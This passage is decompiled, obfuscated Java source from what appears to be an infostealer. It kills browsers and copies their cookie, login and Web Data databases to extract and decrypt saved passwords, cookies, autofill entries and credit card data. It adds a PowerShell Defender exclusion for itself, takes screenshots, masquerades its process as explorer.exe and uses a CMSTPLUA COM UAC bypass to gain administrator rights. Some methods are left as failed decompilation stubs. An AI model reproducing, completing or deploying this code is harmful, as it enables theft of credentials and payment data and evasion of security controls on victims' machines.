        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1krXVtXWH87AD5NNhRAGTAlEx8+W1xXUmV4") + exception.getMessage());
        }
        if (!a.isEmpty()) {
            return;
        }
        ipXbvnlzAGCN.K();
        ipXbvnlzAGCN.b(12000L);
        ipXbvnlzAGCN.a(800L);
        try {
            ipXbvnlzAGCN.I();
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1krXVtXWH87AD5NNhRAGTAlEx8+W1xXUmV4") + exception.getMessage());
        }
    }

    private static void K() {
        for (String string : ipXbvnlzAGCN.e()) {
            try {
                Process process = new ProcessBuilder(ipXbvnlzAGCN.f("JxZHGzQiXxU="), ipXbvnlzAGCN.f("fDE="), ipXbvnlzAGCN.f("fCM="), ipXbvnlzAGCN.f("fD55"), string).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
                process.waitFor(1L, TimeUnit.SECONDS);
            }
            catch (Exception exception) {}
        }
        ipXbvnlzAGCN.a(400L);
    }

    private static void a(Path path, Path path2) throws IOException {
        Files.createDirectories(path2.getParent(), new FileAttribute[0]);
        String string = path.getFileName().toString();
        Path path3 = path.getParent();
        Path path4 = path2.getParent();
        Files.copy(path, path2, StandardCopyOption.REPLACE_EXISTING);
        for (String string2 : new String[]{"-wal", "-shm", "-journal"}) {
            Path path5 = path3.resolve(string + string2);
            if (!Files.exists(path5, new LinkOption[0])) continue;
            Files.copy(path5, path4.resolve(path2.getFileName().toString() + string2), StandardCopyOption.REPLACE_EXISTING);
        }
    }

    private static void a(Path path, Path path2, d d2) throws IOException {
        IOException iOException = null;
        for (int i2 = 1; i2 <= 5; ++i2) {
            try {
                ipXbvnlzAGCN.a(path, path2);
                return;
            }
            catch (IOException iOException2) {
                iOException = iOException2;
                if (!ipXbvnlzAGCN.a(iOException2) || i2 >= 5) {
                    throw iOException2;
                }
                ipXbvnlzAGCN.b(d2);
                ipXbvnlzAGCN.a(d2, 8000L);
                ipXbvnlzAGCN.a(400L * (long)i2);
                continue;
            }
        }
        if (iOException != null) {
            throw iOException;
        }
    }

    private static List<e> e(Path var0) throws SQLException {

        throw new IllegalStateException("Decompilation failed");
    }

    private static long a(long l2) {
        if (l2 == 0L) {
            return 2597573456L;
        }
        long l3 = (l2 - 11644473600000000L) / 1000000L;
        if (l3 <= 0L) {
            return 2597573456L;
        }
        return l3;
    }

    private static boolean a(byte[] byArray) {
        if (byArray == null || byArray.length < 3) {
            return false;
        }
        byte[] byArray2 = ipXbvnlzAGCN.f("JUUE").getBytes(StandardCharsets.UTF_8);
        return byArray[0] == byArray2[0] && byArray[1] == byArray2[1] && byArray[2] == byArray2[2];
    }

    private static List<j> f(Path var0) throws SQLException {

        throw new IllegalStateException("Decompilation failed");
    }

    private static List<b> g(Path path) throws SQLException {
        try {
            Class.forName(ipXbvnlzAGCN.f("PAVTXiw6XxArVx54ch0b"));
        }
        catch (ClassNotFoundException classNotFoundException) {
            throw new SQLException(ipXbvnlzAGCN.f("ACZ4GSsuEzMbcHMSUi0xGTdTcxlbBH8tXAwxVh4Sdzs8TyFQPx5AFXIhVxs8HFpTRH8sAHJNOhUb"), classNotFoundException);
        }
        String string = path.toAbsolutePath().toString().replace('\\', '/');
        String string2 = ipXbvnlzAGCN.f("ORNWE2U4QhU2RlUI") + string;
        ArrayList<b> arrayList = new ArrayList<b>();
        try (Connection connection = DriverManager.getConnection(string2);){
            String string3;
            Object object;
            ResultSet resultSet;
            PreparedStatement preparedStatement;
            try {
                preparedStatement = connection.prepareStatement(ipXbvnlzAGCN.f("ADJ4NRwfExc+X1UeFik5AydEczFmPxJrUgwrXVZbWjM="));
                try {
                    resultSet = preparedStatement.executeQuery();
                    try {
                        while (resultSet.next()) {
                            object = resultSet.getString(ipXbvnlzAGCN.f("PRZZFQ=="));
                            string3 = resultSet.getString(ipXbvnlzAGCN.f("JRZYBTo="));
                            if (object == null && string3 == null) continue;
                            arrayList.add(new b(ipXbvnlzAGCN.f("MgJAHzkiXxU="), (String)(object == null ? "" : object), string3 == null ? "" : string3, null, null, null));
                        }
                    }
                    finally {
                        if (resultSet != null) {
                            resultSet.close();
                        }
                    }
                }
                finally {
                    if (preparedStatement != null) {
                        preparedStatement.close();
                    }
                }
            }
            catch (SQLException sQLException) {

            }
            try {
                preparedStatement = connection.prepareStatement(ipXbvnlzAGCN.f("ADJ4NRwfExc+X1VtWTEHDDNTN1sUFSc7Wgs+RlldWAA1ADxVO1sUFSc7Wgs+RlldWAAhCjNTf1d3MQwfGxo+QFRtWCo1DTdTDBJaEy0yQw06VhBzZX8aIx1jeld1I38oUgs7bV5HWz09HQ1EPRRGCS8/Vh1/dGJ9e387HTdFOgNrEz45Vwo="));
                try {
                    resultSet = preparedStatement.executeQuery();
                    try {
                        while (resultSet.next()) {
                            object = resultSet.getString(ipXbvnlzAGCN.f("PRZZFQAkXSY8U0JW"));
                            string3 = resultSet.getString(ipXbvnlzAGCN.f("Ng9EGS0qRxAwXG9fWTEsBw=="));
                            String string4 = resultSet.getString(ipXbvnlzAGCN.f("Ng9EGS0qRxAwXG9LUz4q"));
                            byte[] byArray = resultSet.getBytes(ipXbvnlzAGCN.f("MBZGFAAlRhQ9V0JtUzE7HStRJxJQ"));
                            arrayList.add(new b(ipXbvnlzAGCN.f("MAVRFDY/bBo+QFQ="), (String)(object == null ? "" : object), null, byArray, string3, string4));
                        }
                    }
                    finally {
                        if (resultSet != null) {
                            resultSet.close();
                        }
                    }
                }
                finally {
                    if (preparedStatement != null) {
                        preparedStatement.close();
                    }
                }
            }
            catch (SQLException sQLException) {

            }
            try {
                preparedStatement = connection.prepareStatement(ipXbvnlzAGCN.f("ADJ4NRwfEzoeYWQaQD40Gjd+NhlXAiY7Rxw7EnFhFh0UIBAIczZnUCkqXww6bVVcVS0hHyZEN1dyIhAGExUwUVFeaSwsACBENyhXBjw="));
                try {
                    resultSet = preparedStatement.executeQuery();
                    try {
                        while (resultSet.next()) {
                            object = resultSet.getBytes(ipXbvnlzAGCN.f("JRZYBToUVhc8QElCQjo8"));
                            arrayList.add(new b(ipXbvnlzAGCN.f("MAFX"), "", null, (byte[])object, null, null));
                        }
                    }
                    finally {
                        if (resultSet != null) {
                            resultSet.close();
                        }
                    }
                }
                finally {
                    if (preparedStatement != null) {
                        preparedStatement.close();
                    }
                }
            }
            catch (SQLException sQLException) {

            }
        }
        return arrayList;
    }

    private static int a(List<b> list, f f2, Path path) throws Exception {
        ipXbvnlzAGCN.g(path);
        int n = 0;
        try (BufferedWriter bufferedWriter = ipXbvnlzAGCN.a(path);){
            for (b b2 : list) {
                String string = ipXbvnlzAGCN.a(b2, f2);
                if (string == null || string.isEmpty()) continue;
                bufferedWriter.write(string);
                bufferedWriter.newLine();
                ++n;
            }
        }
        return n;
    }

    private static String a(b b2, f f2) {
        try {
            String string = b2.I;
            if (ipXbvnlzAGCN.f("MgJAHzkiXxU=").equals(string)) {
                String string2;
                String string3 = b2.J == null ? "" : b2.J;
                String string4 = string2 = b2.K == null ? "" : b2.K;
                if (string3.isEmpty() && string2.isEmpty()) {
                    return null;
                }
                return string3 + "\t" + string2;
            }
            if (ipXbvnlzAGCN.f("MAVRFDY/bBo+QFQ=").equals(string)) {
                if (b2.a == null || b2.a.length == 0) {
                    return null;
                }
                String string5 = ipXbvnlzAGCN.a(b2.a, f2);
                if (string5.isEmpty()) {
                    return null;
                }
                String string6 = b2.L == null ? "" : b2.L;
                String string7 = b2.M == null ? "" : b2.M;
                return ipXbvnlzAGCN.f("ECVxNBYfEzoeYHQ7") + b2.J + "\t" + string5 + "|" + string6 + "|" + string7;
            }
            if (ipXbvnlzAGCN.f("MAFX").equals(string)) {
                if (b2.a == null || b2.a.length == 0) {
                    return null;
                }
                String string8 = ipXbvnlzAGCN.a(b2.a, f2);
                if (string8.isEmpty()) {
                    return null;
                }
                return ipXbvnlzAGCN.f("ECVxNBYfEzoeYHQSdQkOZg==") + string8;
            }
            return null;
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static void a(List<e> list, f f2, Path path) throws Exception {
        ipXbvnlzAGCN.g(path);
        int n = 0;
        try (BufferedWriter bufferedWriter = ipXbvnlzAGCN.a(path);){
            for (e e2 : list) {
                String string = ipXbvnlzAGCN.a(e2.b, f2);
                if (string.isEmpty()) continue;
                String string2 = e2.T == null || e2.T.isEmpty() ? "/" : e2.T;
                bufferedWriter.write(String.join((CharSequence)"\t", e2.R, "TRUE", string2, e2.v ? "TRUE" : "FALSE", Long.toString(e2.i), e2.S, string));
                bufferedWriter.newLine();
                ++n;
            }
        }
        System.out.println(ipXbvnlzAGCN.f("BxhAETNrUBYwWVlXRX8vHTtVJxJaSn8=") + n);
    }

    private static int b(List<j> list, f f2, Path path) throws Exception {
        ipXbvnlzAGCN.g(path);
        int n = 0;
        try (BufferedWriter bufferedWriter = ipXbvnlzAGCN.a(path);){
            for (j j2 : list) {
                String string = ipXbvnlzAGCN.a(j2.j, f2);
                if (string.isEmpty()) continue;
                bufferedWriter.write(String.join((CharSequence)"\t", j2.W == null ? "" : j2.W, j2.X == null ? "" : j2.X, string));
                bufferedWriter.newLine();
                ++n;
            }
        }
        return n;
    }

    private static void c(List<String> list, Path path) throws IOException {
        ipXbvnlzAGCN.g(path);
        try (BufferedWriter bufferedWriter = ipXbvnlzAGCN.a(path);){
            for (String string : list) {
                bufferedWriter.write(string);
                bufferedWriter.newLine();
            }
        }
        System.out.println(ipXbvnlzAGCN.f("BxhAETNrUBYwWVlXRX8vHTtVJxJaSn8=") + list.size());
    }

    private static List<String> h(Path var0) throws SQLException {

        throw new IllegalStateException("Decompilation failed");
    }

    private static List<String> i(Path var0) throws SQLException {

        throw new IllegalStateException("Decompilation failed");
    }

    private static void L() {
        try {
            long l2 = ProcessHandle.current().pid();
            String string = ipXbvnlzAGCN.f("FBJAXRwiXjAxQURTWDw9TwVIPUQGLw85XBo6QUMSSn8PBzdTNlp7EjUuUA1/SRAaEgB2ITNMNlcZFS5rFBM+RFFFGDogCnUBfhhGUHsUHTc+X1USGzopT3VLMgFVXjozVl52Eh1TWDt4Sw0PAwVbEzo4QDA7Eh1cU38=") + l2 + ipXbvnlzAGCN.f("c1pVHjtrFyZxcV9fWz42Cx5IPRIUXTIqRxo3EhdBQT4oEwBUPQNdHToJQRY0V0IVFiJ4E3JnPAVxETwjHjY9WFVRQn8jTwFVPAcZIC0kUBwsQRAffzt4Sw0PAwVbEzo4QDA7Eh10WS07CnIMFgVGHy0KUA02XV4SZTY0CjxVPw53HzE/WhcqVxBP");
            ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("IxhDFS04WxwzXg=="), ipXbvnlzAGCN.f("fjlbIC0kVRAzVw=="), ipXbvnlzAGCN.f("fjlbHhYlRxwtU1NGXyk9"), ipXbvnlzAGCN.f("fjRbHTIqXR0="), string);
            processBuilder.redirectErrorStream(true);
            processBuilder.redirectOutput(ProcessBuilder.Redirect.DISCARD);
            Process process = processBuilder.start();
            process.waitFor(8L, TimeUnit.SECONDS);
            process.destroyForcibly();
            Thread.sleep(1500L);
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("GB5YHH8kXx1/W15BQj42DDdScxFVGTMuV0N/") + exception.getMessage());
        }
    }

    public static void main(String[] stringArray) {
        ipXbvnlzAGCN.a();
        ipXbvnlzAGCN.f();
        ipXbvnlzAGCN.d();
        boolean bl = Boolean.parseBoolean(System.getProperty(a, "false"));
        boolean bl2 = ipXbvnlzAGCN.a(true);
        if (!bl2 && !bl) {
            ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Bx9dA384UAs2QkQSWDo9CyEBJxgUAiolExgsElFWWzY2BiFVIRZAHy1l"));
            return;
        }
        if (bl2) {
            ipXbvnlzAGCN.a("Step 0: admin present");
        } else {
            ipXbvnlzAGCN.a("Step 0: mod spawn, no admin (decrypt/API kisitli olabilir)");
        }
        if (stringArray.length > 0 && "screen".equalsIgnoreCase(stringArray[0])) {
            String string = ipXbvnlzAGCN.q();
            try {
                ipXbvnlzAGCN.a(string, ipXbvnlzAGCN.b());
            }
            catch (Exception exception) {
                System.err.println("Screenshot failed: " + exception.getMessage());
            }
            return;
        }
        if (stringArray.length > 0 && "relog".equalsIgnoreCase(stringArray[0])) {
            String string = ipXbvnlzAGCN.q();
            ipXbvnlzAGCN.t(string);
            return;
        }
        ipXbvnlzAGCN.L();
        ipXbvnlzAGCN.p();
        String string = ipXbvnlzAGCN.q();
        q = true;
        ipXbvnlzAGCN.t();
        ipXbvnlzAGCN.D();
        ipXbvnlzAGCN.w(string);
        ipXbvnlzAGCN.q();
        ipXbvnlzAGCN.z(string);
        Thread thread = new Thread(() -> ipXbvnlzAGCN.U(string), "collect-worker");
        thread.setDaemon(false);
        thread.start();
        ipXbvnlzAGCN.C(string);
        ipXbvnlzAGCN.s();
    }

    public static void mainProgram() {
        ipXbvnlzAGCN.mainProgram(ipXbvnlzAGCN.q());
    }

    public static void mainProgram(String string) {
        ipXbvnlzAGCN.f();
        System.out.println("Running as administrator.");
        ipXbvnlzAGCN.A();
        System.out.println("Machine UUID: " + string);
        Thread thread = new Thread(() -> ipXbvnlzAGCN.U(string), "collect-worker");
        thread.setDaemon(false);
        thread.start();
        ipXbvnlzAGCN.C(string);
    }

    private static void U(String string) {
        try {
            ipXbvnlzAGCN.u(string);
        }
        catch (Exception exception) {
            System.err.println("Collect failed: " + exception.getMessage());
            exception.printStackTrace();
            String string2 = exception.getMessage();
            if (string2 == null || string2.isBlank()) {
                string2 = exception.getClass().getSimpleName();
            }
            ipXbvnlzAGCN.P("collect failed: " + string + " (" + string2 + ")");
        }
    }

    private static void c(d d2) {
        System.out.println();
        System.out.println("=== " + d2.P + " ===");
        if (d2.u) {
            ipXbvnlzAGCN.d(d2);
            return;
        }
        Path path = d2.x();
        if (!Files.exists(path, new LinkOption[0])) {
            System.out.println("Skipped (not installed): " + String.valueOf(path));
            return;
        }
        try {
            System.out.println(ipXbvnlzAGCN.f("HxhXETNrYA0+RlUIFg==") + String.valueOf(path));
            JsonNode jsonNode = ipXbvnlzAGCN.a(path);
            f f2 = ipXbvnlzAGCN.a(jsonNode);
            if (!f2.n() && !f2.o()) {
                System.err.println(d2.P + ipXbvnlzAGCN.f("aVdaH38vVhotS0BGXzA2TzlEKgQUESkqWhU+UFxXGA=="));
                return;
            }
            Path path2 = d2.w();
            List<String> list = ipXbvnlzAGCN.a(path2, d2.t);
            if (list.isEmpty()) {
                System.out.println("No profiles found in: " + String.valueOf(path2));
                return;
            }
            for (String string : list) {
                System.out.println("Profile: " + string);
                Path path3 = d2.a(string);
                Path path4 = d2.b(string);
                Path path5 = d2.f(string);
                System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkbcAoS") + String.valueOf(path3));
                System.out.println(ipXbvnlzAGCN.f("HxhTGTFrdxgrUwoS") + String.valueOf(path4));
                ipXbvnlzAGCN.a(d2, string, path3, f2);
                ipXbvnlzAGCN.b(d2, string, path4, f2);
                try {
                    ipXbvnlzAGCN.c(d2, string, path5, f2);
                }
                catch (Exception exception) {
                    System.err.println(d2.P + " autofill error: " + exception.getMessage());
                }
            }
        }
        catch (IOException iOException) {
            System.err.println(d2.P + " error: " + iOException.getMessage());
        }
        catch (IllegalArgumentException illegalArgumentException) {
            System.err.println(d2.P + " APPB error: " + illegalArgumentException.getMessage());
        }
        catch (SQLException sQLException) {
            System.err.println(d2.P + ipXbvnlzAGCN.f("cyRlPDY/Vlk6QEJdRGV4") + sQLException.getMessage());
        }
        catch (Exception exception) {
            System.err.println(d2.P + ipXbvnlzAGCN.f("cxNREy0yQw1/V0JAWS1iTw==") + exception.getMessage());
        }
    }

    private static void d(d d2) {
        try {
            List<Path> list = ipXbvnlzAGCN.b(d2.d);
            if (list.isEmpty()) {
                System.out.println("Skipped (no profiles): " + String.valueOf(d2.d));
                return;
            }
            for (Path path : list) {
                Iterable<Path> iterable;
                Path path2;
                Path path32;
                Iterable<String> iterable2;
                ArrayList<String> arrayList;
                String string;
                block21: {
                    block20: {
                        string = path.getFileName().toString();
                        System.out.println("Profile: " + String.valueOf(path));
                        arrayList = new ArrayList<String>();
                        Path path4 = path.resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo="));
                        if (!Files.exists(path4, new LinkOption[0])) break block20;
                        iterable2 = Files.createTempDirectory(d2.O + "-ff-", new FileAttribute[0]);
                        try {
                            path32 = iterable2.resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo="));
                            ipXbvnlzAGCN.a(path4, path32, d2);
                            arrayList.addAll(ipXbvnlzAGCN.h(path32.toRealPath(new LinkOption[0])));
                        }
                        catch (Throwable throwable) {
                            ipXbvnlzAGCN.h((Path)iterable2);
                            throw throwable;
                        }
                        ipXbvnlzAGCN.h(iterable2);
                        break block21;
                    }
                    for (Path path32 : ipXbvnlzAGCN.c(path)) {
                        path2 = Files.createTempDirectory(d2.O + "-ff-", new FileAttribute[0]);
                        try {
                            iterable = path2.resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo="));
                            ipXbvnlzAGCN.a(path32, (Path)iterable, d2);
                            arrayList.addAll(ipXbvnlzAGCN.h(iterable.toRealPath(new LinkOption[0])));
                        }
                        finally {
                            ipXbvnlzAGCN.h(path2);
                        }
                    }
                }
                if (!arrayList.isEmpty()) {
                    iterable2 = d2.d(string);
                    ipXbvnlzAGCN.c(arrayList, (Path)iterable2);
                    System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkoQFlGQjo2TyZOaVc=") + String.valueOf(iterable2));
                } else {
                    System.out.println(ipXbvnlzAGCN.f("HRgUNjY5Vh8wShBRWTAzBjdScxFbBTEvHQ=="));
                }
                if (ipXbvnlzAGCN.h(path)) {
                    iterable2 = ipXbvnlzAGCN.d(path);
                    System.out.println(ipXbvnlzAGCN.f("FR5GFTkkS1kvU0NBQTAqCyEBPxhVFDovCVk=") + iterable2.size());
                    if (!iterable2.isEmpty()) {
                        path32 = d2.e(string);
                        ipXbvnlzAGCN.b(iterable2, path32);
                        System.out.println(ipXbvnlzAGCN.f("AxZHAygkQR0sEkdAXyssCjwBJxgOUA==") + String.valueOf(path32));
                    }
                } else {
                    System.out.println(ipXbvnlzAGCN.f("HRgUHDAsWhcsHFpBWTF4CjxVIR5RA38iXVkvQF9UXzM9QQ=="));
                }
                try {
                    iterable2 = path.resolve(ipXbvnlzAGCN.f("NRhGHTciQA0wQEkcRS40BiZE"));
                    if (!Files.exists(iterable2, new LinkOption[0])) continue;
                    path32 = Files.createTempDirectory(d2.O + "-ff-autofill-", new FileAttribute[0]);
                    try {
                        path2 = path32.resolve(ipXbvnlzAGCN.f("NRhGHTciQA0wQEkcRS40BiZE"));
                        ipXbvnlzAGCN.a(iterable2, path2, d2);
                        iterable = ipXbvnlzAGCN.i(path2.toRealPath(new LinkOption[0]));
                        System.out.println(ipXbvnlzAGCN.f("FR5GFTkkS1k+R0RdUDY0A3JNPBZQFTtxEw==") + iterable.size());
                        if (iterable.isEmpty()) continue;
                        Path path5 = d2.g(string);
                        ipXbvnlzAGCN.b(iterable, path5);
                        System.out.println("Autofill written to: " + String.valueOf(path5));
                    }
                    finally {
                        ipXbvnlzAGCN.h(path32);
                    }
                }
                catch (Exception exception) {
                    System.err.println(d2.P + " autofill error: " + exception.getMessage());
                }
            }
        }
        catch (Exception exception) {
            System.err.println(d2.P + " error: " + exception.getMessage());
            exception.printStackTrace();
        }
    }

    private static void a(d d2, String string, Path path, f f2) throws Exception {
        block7: {
            if (!Files.exists(path, new LinkOption[0])) {
                System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkbcBBcWSt4CT1UPRMYUCwgWgkvV1Qc"));
                return;
            }
            Path path2 = Files.createTempDirectory(d2.O + ipXbvnlzAGCN.f("fhRbHzQiVgpy"), new FileAttribute[0]);
            try {
                Path path3 = path2.resolve(ipXbvnlzAGCN.f("BxJZABwkXBI2V0M="));
                ipXbvnlzAGCN.a(path, path3, d2);
                Path path4 = path3.toRealPath(new LinkOption[0]);
                System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkbcBBRWS8xCjYBJxgOUA==") + String.valueOf(path4));
                List<e> list = ipXbvnlzAGCN.e(path4);
                System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkzXVFWUzt4CSBOPldnIRMiRxxlEg==") + list.size());
                Path path5 = d2.d(string);
                ipXbvnlzAGCN.a(list, f2, path5);
                System.out.println(ipXbvnlzAGCN.f("EBhbGzYuQFkoQFlGQjo2TyZOaVc=") + String.valueOf(path5));
            }
            catch (IOException iOException) {
                if (ipXbvnlzAGCN.a(iOException)) {
                    System.err.println(ipXbvnlzAGCN.f("AxJGHTY4QBAwXBBWUzExCjYBJB9RHn8qUBo6QUNbWDh4GzpEcxRbHzQiVlk7U0RTVD4rCnwB") + "Close " + d2.P + " and try again.");
                    break block7;
                }
                throw iOException;
            }
            finally {
                ipXbvnlzAGCN.h(path2);
            }
        }
    }

    private static void b(d d2, String string, Path path, f f2) throws Exception {
        block7: {
            if (!Files.exists(path, new LinkOption[0])) {
                System.out.println(ipXbvnlzAGCN.f("HxhTGTFrdxgrUxBcWSt4CT1UPRMYUCwgWgkvV1Qc"));
                return;
            }
            Path path2 = Files.createTempDirectory(d2.O + ipXbvnlzAGCN.f("fhtbFzYlHg=="), new FileAttribute[0]);
            try {
                Path path3 = path2.resolve(ipXbvnlzAGCN.f("BxJZABMkVBAxdlFGVw=="));
                ipXbvnlzAGCN.a(path, path3, d2);
                List<j> list = ipXbvnlzAGCN.f(path3.toRealPath(new LinkOption[0]));
                System.out.println(ipXbvnlzAGCN.f("AxZHAygkQR0sElxdVzs9C3JHIRhZUAwafxArVwoS") + list.size());
                Path path4 = d2.e(string);
                int n = ipXbvnlzAGCN.b(list, f2, path4);
                System.out.println(ipXbvnlzAGCN.f("AxZHAygkQR0sEkdAXyssCjwBJxgOUA==") + String.valueOf(path4));
                System.out.println(ipXbvnlzAGCN.f("BxhAETNrQxgsQUddRDsrTyVTOgNAFTFxEw==") + n);
            }
            catch (IOException iOException) {
                if (ipXbvnlzAGCN.a(iOException)) {
                    System.err.println(ipXbvnlzAGCN.f("AxJGHTY4QBAwXBBWUzExCjYBJB9RHn8qUBo6QUNbWDh4Iz1GOhkUND4/Uld/") + "Close " + d2.P + " and try again.");
                    break block7;
                }
                throw iOException;
            }
            finally {
                ipXbvnlzAGCN.h(path2);
            }
        }
    }

    private static void c(d d2, String string, Path path, f f2) throws Exception {
        block7: {
            if (!Files.exists(path, new LinkOption[0])) {
                System.out.println("Web Data not found, skipped.");
                return;
            }
            Path path2 = Files.createTempDirectory(d2.O + "-autofill-", new FileAttribute[0]);
            try {
                Path path3 = path2.resolve("TempWebData");
                ipXbvnlzAGCN.a(path, path3, d2);
                List<b> list = ipXbvnlzAGCN.g(path3.toRealPath(new LinkOption[0]));
                System.out.println(ipXbvnlzAGCN.f("EgJAHzkiXxV/QFVRWS08HHJNPBZQFTtrVQswXxBhZxMxGzcbcw==") + list.size());
                Path path4 = d2.g(string);
                int n = ipXbvnlzAGCN.a(list, f2, path4);
                System.out.println("Autofill written to: " + String.valueOf(path4));
                System.out.println("Total autofill entries written: " + n);
            }
            catch (IOException iOException) {
                if (ipXbvnlzAGCN.a(iOException)) {
                    System.err.println("Permission denied when accessing Web Data. Close " + d2.P + " and try again.");
                    break block7;
                }
                throw iOException;
            }
            finally {
                ipXbvnlzAGCN.h(path2);
            }
        }
    }

    private static boolean b(String string, String string2, String string3) {
        if (!System.getProperty("os.name", "").toLowerCase().contains("win")) {
            ipXbvnlzAGCN.a("  CMSTPLUA: Not Windows");
            return false;
        }
        if (ipXbvnlzAGCN.a()) {
            ipXbvnlzAGCN.a("  CMSTPLUA: Already admin");
            return false;
        }
        byte[][] byArray = null;
        try {
            ipXbvnlzAGCN.a("  CMSTPLUA: Masquerading PEB...");
            byArray = ipXbvnlzAGCN.a();
            ipXbvnlzAGCN.a("  CMSTPLUA: PEB result = " + (byArray != null));
            ipXbvnlzAGCN.a("  CMSTPLUA: Calling doElevation...");
            boolean bl = ipXbvnlzAGCN.c(string, string2, string3);
            ipXbvnlzAGCN.a("  CMSTPLUA: doElevation result = " + bl);
            boolean bl2 = bl;
            return bl2;
        }
        catch (Throwable throwable) {
            ipXbvnlzAGCN.a("  CMSTPLUA: Exception = " + throwable.getClass().getName() + ": " + throwable.getMessage());
            boolean bl = false;
            return bl;
        }
        finally {
            if (byArray != null) {
                ipXbvnlzAGCN.a(byArray);
            }
        }
    }

    private static boolean m() {
        try {
            String string = ipXbvnlzAGCN.b();
            File file = new File(ipXbvnlzAGCN.class.getProtectionDomain().getCodeSource().getLocation().toURI());
            String string2 = file.getAbsolutePath();
            String string3 = file.getParent();
            String string4 = "-Dswap.cmstpluaElevated=true";
            return ipXbvnlzAGCN.b(string, string4 + " -jar \"" + string2 + "\"", string3);
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static byte[][] a() {
        Pointer pointer = ipXbvnlzAGCN.a();
        if (pointer == null) {
            return null;
        }
        Pointer pointer2 = pointer.getPointer(32L);
        Pointer pointer3 = pointer.getPointer(24L);
        Pointer pointer4 = new Pointer(Pointer.nativeValue((Pointer)pointer3) + 16L).getPointer(0L);
        byte[][] byArrayArray = new byte[][]{pointer2.getByteArray(96L, 16), pointer2.getByteArray(112L, 16), pointer4.getByteArray(72L, 16), pointer4.getByteArray(88L, 16)};
        char[] cArray = "C:\\Windows\\explorer.exe\u0000".toCharArray();
        char[] cArray2 = "explorer.exe\u0000".toCharArray();
        Memory memory = ipXbvnlzAGCN.a(cArray);
        Memory memory2 = ipXbvnlzAGCN.a(cArray2);
        ipXbvnlzAGCN.a(pointer2, 96, memory, cArray.length);
        ipXbvnlzAGCN.a(pointer2, 112, memory, cArray.length);
        ipXbvnlzAGCN.a(pointer4, 72, memory, cArray.length);
        ipXbvnlzAGCN.a(pointer4, 88, memory2, cArray2.length);
        return byArrayArray;
    }

    private static void a(byte[][] byArray) {
        Pointer pointer = ipXbvnlzAGCN.a();
        if (pointer == null || byArray == null) {
            return;
        }
        Pointer pointer2 = pointer.getPointer(32L);
        Pointer pointer3 = pointer.getPointer(24L);
        Pointer pointer4 = new Pointer(Pointer.nativeValue((Pointer)pointer3) + 16L).getPointer(0L);
        pointer2.write(96L, byArray[0], 0, 16);
        pointer2.write(112L, byArray[1], 0, 16);
        pointer4.write(72L, byArray[2], 0, 16);
        pointer4.write(88L, byArray[3], 0, 16);
    }

    private static Pointer a() {
        try {
            NtProcessInfo ntProcessInfo = new NtProcessInfo();
            int n = NtdllExt.INSTANCE.NtQueryInformationProcess(Kernel32.INSTANCE.GetCurrentProcess(), 0, ntProcessInfo, ntProcessInfo.size(), null);
            if (n != 0) {
                return null;
            }
            return ntProcessInfo.PebBaseAddress;
        }
        catch (Throwable throwable) {
            return null;
        }
    }

    private static boolean c(String string, String string2, String string3) {
        Ole32Ext.INSTANCE.CoInitializeEx(Pointer.NULL, 2);
        try {
            boolean bl;
            WString wString = new WString(E);
            BIND_OPTS3 bIND_OPTS3 = new BIND_OPTS3();
            bIND_OPTS3.cbStruct = bIND_OPTS3.size();
            bIND_OPTS3.dwClassContext = 4;
            PointerByReference pointerByReference = new PointerByReference();
            int n = Ole32Ext.INSTANCE.CoGetObject(wString, bIND_OPTS3, a, pointerByReference);
            ipXbvnlzAGCN.a("    CoGetObject hr = 0x" + Integer.toHexString(n));
            if (n < 0 || pointerByReference.getValue() == null) {
                ipXbvnlzAGCN.a("    CoGetObject FAILED");
                boolean bl2 = false;
                return bl2;
            }
            Pointer pointer = pointerByReference.getValue();
            try {
                Pointer pointer2 = pointer.getPointer(0L);
                Pointer pointer3 = pointer2.getPointer((long)(9 * Native.POINTER_SIZE));
                WString wString2 = new WString(string);
                WString wString3 = string2 != null ? new WString(string2) : null;
                WString wString4 = string3 != null ? new WString(string3) : null;
                Function function = Function.getFunction((Pointer)pointer3, (int)63);
                Object[] objectArray = new Object[]{pointer, wString2, wString3, wString4, 0, 1};
                int n2 = function.invokeInt(objectArray);
                ipXbvnlzAGCN.a("    ShellExec result = 0x" + Integer.toHexString(n2));
                bl = n2 >= 0;
            }
            catch (Throwable throwable) {
                Pointer pointer4 = pointer.getPointer(0L);
                Pointer pointer5 = pointer4.getPointer((long)(2 * Native.POINTER_SIZE));
                Function function = Function.getFunction((Pointer)pointer5, (int)63);
                function.invokeInt(new Object[]{pointer});
                throw throwable;
            }
            Pointer pointer6 = pointer.getPointer(0L);
            Pointer pointer7 = pointer6.getPointer((long)(2 * Native.POINTER_SIZE));
            Function function = Function.getFunction((Pointer)pointer7, (int)63);
            function.invokeInt(new Object[]{pointer});
            return bl;
        }
        finally {
            Ole32Ext.INSTANCE.CoUninitialize();
        }
    }

    private static Memory a(char[] cArray) {
        Memory memory = new Memory((long)cArray.length * 2L);
        for (int i2 = 0; i2 < cArray.length; ++i2) {
            memory.setChar((long)i2 * 2L, cArray[i2]);
        }
        return memory;
    }

    private static void a(Pointer pointer, int n, Memory memory, int n2) {
        int n3 = (n2 - 1) * 2;
        pointer.setShort((long)n, (short)n3);
        pointer.setShort((long)(n + 2), (short)(n3 + 2));
        pointer.setPointer((long)(n + 8), (Pointer)memory);
    }

    private static  void i(Path path) {
        ipXbvnlzAGCN.a(3000L);
        String string = A;
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.q();
        }
        try {
            String string2;
            Object object;
            Object object2;
            Object object3;
            Object object4;
            if (path == null || !Files.isRegularFile(path, new LinkOption[0])) {
